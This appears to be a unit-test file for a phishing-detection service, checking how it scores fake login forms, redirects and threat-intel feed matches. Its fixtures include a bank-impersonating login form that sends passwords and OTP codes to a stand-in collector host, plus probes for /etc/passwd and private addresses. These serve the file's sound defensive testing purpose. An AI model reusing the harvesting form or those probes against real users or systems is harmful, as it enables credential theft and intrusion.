import os
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from unittest import mock

from app import agents, threat_intel
from app.deep_scan import scan_url
from app.schemas import AnalysisRequest

PAGES = {
    "/login": (200, """<html><head><title>Emirates NBD Secure Login</title>
        </head><body><h1>Emirates NBD</h1>
        <form method="post" action="http://collector.example.net/harvest">
        <input name="username"><input type="password" name="password">
        <input name="otp" autocomplete="one-time-code">
        </form></body></html>"""),
    "/benign": (200, """<html><head><title>Local Bakery</title></head>
        <body><p>Fresh bread daily.</p>
        <form action="/search"><input name="q"></form></body></html>"""),
    "/card": (200, """<html><head><title>Pay fine</title></head><body>
        <form method="post" action="/pay">
        <input name="card_number" autocomplete="cc-number">
        <input name="cvv"></form></body></html>"""),
    "/meta": (200, """<html><head><title>Redirecting</title>
        <meta http-equiv="refresh" content="0; url=https://evil.example.net/x">
        </head><body>Please wait</body></html>"""),
    "/js": (200, """<html><head><title>Wait</title></head><body>
        <script>window.location = "https://evil.example.net/landing";</script>
        </body></html>"""),
}


class _Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/redirect":
            self.send_response(302)
            self.send_header("Location", "/login")
            self.end_headers()
            return
        if self.path == "/redirect-private":
            self.send_response(302)
            self.send_header("Location", "http://10.0.0.1/admin")
            self.end_headers()
            return
        status, body = PAGES.get(self.path, (404, "<html><body>no</body></html>"))
        payload = body.encode()
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def log_message(self, *args):
        pass


def codes(evidence):
    return {e.code for e in evidence}


class DeepScanFixture(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever,
                                      daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()

    def url(self, path):
        return f"http://127.0.0.1:{self.port}{path}"

    def scan(self, path):
        return scan_url(self.url(path),
                        allow_private_hosts=frozenset({"127.0.0.1"}))


class TestDeepScan(DeepScanFixture):
    def test_brand_login_form_posting_elsewhere(self):
        findings = self.scan("/login")
        self.assertEqual(findings.error, "")
        self.assertEqual(findings.title, "Emirates NBD Secure Login")
        self.assertEqual(len(findings.forms), 1)
        form = findings.forms[0]
        self.assertTrue(form.has_password)
        self.assertTrue(form.has_otp)
        self.assertEqual(form.action_host, "collector.example.net")
        scored = codes(agents._score_deep_scan(findings))
        self.assertTrue({
            "deep_password_brand_impersonation",
            "deep_form_posts_elsewhere",
            "deep_otp_fields",
            "deep_login_plain_http",
        } <= scored)

    def test_benign_page_scores_nothing(self):
        findings = self.scan("/benign")
        self.assertEqual(findings.error, "")
        self.assertEqual(agents._score_deep_scan(findings), [])

    def test_card_fields_flagged(self):
        findings = self.scan("/card")
        self.assertTrue(findings.forms[0].has_card)
        self.assertIn("deep_card_fields",
                      codes(agents._score_deep_scan(findings)))

    def test_redirect_chain_followed_and_recorded(self):
        findings = self.scan("/redirect")
        self.assertEqual(findings.error, "")
        self.assertTrue(findings.final_url.endswith("/login"))
        self.assertEqual(len(findings.redirect_chain), 2)

    def test_redirect_to_private_address_blocked(self):
        findings = self.scan("/redirect-private")
        self.assertIn("blocked", findings.error)

    def test_meta_refresh_and_js_redirect_elsewhere(self):
        meta = self.scan("/meta")
        self.assertEqual(meta.meta_refresh_host, "evil.example.net")
        self.assertIn("deep_meta_refresh_elsewhere",
                      codes(agents._score_deep_scan(meta)))
        js = self.scan("/js")
        self.assertEqual(js.js_redirect_host, "evil.example.net")
        self.assertIn("deep_js_redirect_elsewhere",
                      codes(agents._score_deep_scan(js)))

    def test_private_host_blocked_by_default(self):
        findings = scan_url(self.url("/login"))
        self.assertIn("blocked", findings.error)
        self.assertEqual(findings.forms, [])

    def test_scheme_and_port_blocked(self):
        self.assertIn("blocked", scan_url("file:///etc/passwd").error)
        self.assertIn("blocked",
                      scan_url("http://8.8.8.8:8080/").error)
        self.assertIn("blocked",
                      scan_url("https://localhost/login").error)

    def test_agent_off_does_no_network(self):
        req = AnalysisRequest(url="https://example.com/login",
                              deep_scan=False)
        with mock.patch.object(agents.deep_scan_module, "scan_url") as scan:
            result = agents.deep_scan_agent(req)
        scan.assert_not_called()
        self.assertEqual(result.score, 0)
        self.assertIn("Deep scan off", result.notes[0])

    def test_agent_never_allows_private_hosts_from_request(self):
        req = AnalysisRequest(url=self.url("/login"), deep_scan=True)
        result = agents.deep_scan_agent(req)
        self.assertEqual(result.evidence, [])
        self.assertTrue(any("blocked" in n for n in result.notes))


class TestThreatIntel(unittest.TestCase):
    def test_txt_feed_and_match_kinds(self):
        feed = threat_intel.parse_feed_text(
            "# comment\nevil-bank.example\n"
            "https://phish.example.net/login/verify\n"
            "sub.bad.example.org\n")
        self.assertEqual(feed.match("https://phish.example.net/login/verify"),
                         ("exact_url", 60))
        self.assertEqual(feed.match("https://evil-bank.example/anything"),
                         ("domain", 50))
        self.assertEqual(feed.match("https://login.evil-bank.example/"),
                         ("subdomain", 45))
        self.assertEqual(feed.match("https://x.sub.bad.example.org/"),
                         ("subdomain", 45))
        self.assertIsNone(feed.match("https://emiratesnbd.com/"))

    def test_csv_feed_with_url_column(self):
        feed = threat_intel.parse_feed_text(
            "id,url,threat\n1,https://bad.example.com/a,phishing\n"
            "2,other-bad.example,malware\n")
        self.assertEqual(feed.entries, 2)
        self.assertEqual(feed.match("https://bad.example.com/a"),
                         ("exact_url", 60))

    def test_urlhaus_style_csv(self):
        feed = threat_intel.parse_feed_text(
            "# URLhaus Database Dump\n# Date: 2026-12-23\n"
            '"id","dateadded","url","url_status","threat"\n'
            '"1","2026-12-23","https://malware.example.top/payload",'
            '"online","malware_download"\n')
        self.assertEqual(feed.entries, 1)
        self.assertEqual(
            feed.match("https://malware.example.top/payload"),
            ("exact_url", 60))

    def test_agent_with_injected_feed(self):
        feed = threat_intel.parse_feed_text("evil-bank.example\n")
        req = AnalysisRequest(url="https://evil-bank.example/login")
        result = agents.threat_intel_agent(req, feed=feed)
        self.assertEqual(result.score, 50)
        self.assertEqual(result.evidence[0].code, "feed_domain")

    def test_agent_without_feed_is_note_only(self):
        with mock.patch.dict(os.environ, {}, clear=True):
            threat_intel.clear_cache()
            result = agents.threat_intel_agent(
                AnalysisRequest(url="https://evil-bank.example/login"))
        self.assertEqual(result.score, 0)
        self.assertIn("No threat-intel feed configured", result.notes[0])

    def test_env_feed_loading_and_caching(self):
        with tempfile.NamedTemporaryFile(
                "w", suffix=".txt", delete=False) as handle:
            handle.write("evil-bank.example\n")
            path = handle.name
        try:
            with mock.patch.dict(
                    os.environ, {threat_intel.ENV_VAR: path}):
                threat_intel.clear_cache()
                feed = threat_intel.configured_feed()
                self.assertIsNotNone(feed)
                self.assertIn("evil-bank.example", feed.domains)
                self.assertIs(threat_intel.configured_feed(), feed)
        finally:
            threat_intel.clear_cache()
            os.unlink(path)


if __name__ == "__main__":
    unittest.main()
